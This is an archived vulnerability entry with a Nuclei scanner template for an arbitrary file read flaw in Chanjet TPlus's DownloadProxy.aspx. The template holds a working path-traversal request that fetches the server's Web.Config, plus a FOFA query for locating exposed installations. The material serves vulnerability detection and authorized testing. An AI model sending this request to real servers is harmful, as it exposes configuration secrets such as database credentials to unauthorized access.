---
title: 'chanjet-tplus-file-read: Chanjet TPlus DownloadProxy.aspx - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: Chanjet TPlus
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/chanjet-tplus-file-read.yaml
biupoc_url: https://poc.biu.life/ti/Larn-gdNQQGCXUPHteRYvX_dLs-56m_mlOrY4Krs6wVEzr5N78dfRuVN-7quN1Uj6rSJ6eD1ZklecxsGWM18bI8x2k29ERISE9b_eCe2a0Ibt9ILjfVA45mNe3snZ5g
references:
- https://s4e.io/tools/chanjet-tplus-arbitrary-file-read
- https://zhuanlan.zhihu.com/p/646157927
- https://www.cnblogs.com/pursue-security/p/17684714.html
- https://github.com/kailing0220/-T-
- https://blog.csdn.net/qq_34780861/article/details/137463828
- https://cn-sec.com/archives/1911698.html
- https://www.cnblogs.com/white-hat/p/16712627.html
- https://www.hacktwohub.com/4630.html
- https://www.gm7.org/archives/89681
---

# chanjet-tplus-file-read: Chanjet TPlus DownloadProxy.aspx - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Larn-gdNQQGCXUPHteRYvX_dLs-56m_mlOrY4Krs6wVEzr5N78dfRuVN-7quN1Uj6rSJ6eD1ZklecxsGWM18bI8x2k29ERISE9b_eCe2a0Ibt9ILjfVA45mNe3snZ5g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Chanjet TPlus
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Chanjet TPlus DownloadProxy.aspx file has an arbitrary file reading vulnerability. An attacker can obtain sensitive files on the server through the vulnerability.

## PoC

```yaml
id: chanjet-tplus-file-read

info:
  name: Chanjet TPlus DownloadProxy.aspx - Arbitrary File Read
  author: SleepingBag945
  severity: high
  description: |
    Chanjet TPlus DownloadProxy.aspx file has an arbitrary file reading vulnerability. An attacker can obtain sensitive files on the server through the vulnerability.
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/webapp/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%20%E7%95%85%E6%8D%B7%E9%80%9AT%2B%20DownloadProxy.aspx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-23,CWE-73
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="畅捷通-TPlus"
  tags: yonyou,chanjet,lfi,tplus,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/tplus/SM/DTS/DownloadProxy.aspx?preload=1&Path=../../Web.Config"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "xml version"
          - "<configuration>"
        condition: and

      - type: word
        part: header
        words:
          - "application/octet-stream"
# digest: 4a0a004730450221008870ebece5147a9dbc7f31f62fc1fdfb9c5145bdffe8af24f02d3913b263158a02207704e9dadd3d46aa884c13c32d5e2e7a1061ad14187bdf978a617c1fb5bbddd9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_chanjet-tplus-file-read-chanjet-tplus-downloadproxy-aspx-arbitrary-file-read.yaml`](../../pocs/2025/2025_chanjet-tplus-file-read-chanjet-tplus-downloadproxy-aspx-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/chanjet-tplus-file-read.yaml
- https://s4e.io/tools/chanjet-tplus-arbitrary-file-read
- https://zhuanlan.zhihu.com/p/646157927
- https://www.cnblogs.com/pursue-security/p/17684714.html
- https://github.com/kailing0220/-T-
- https://blog.csdn.net/qq_34780861/article/details/137463828
- https://cn-sec.com/archives/1911698.html
- https://www.cnblogs.com/white-hat/p/16712627.html
- https://www.hacktwohub.com/4630.html
- https://www.gm7.org/archives/89681
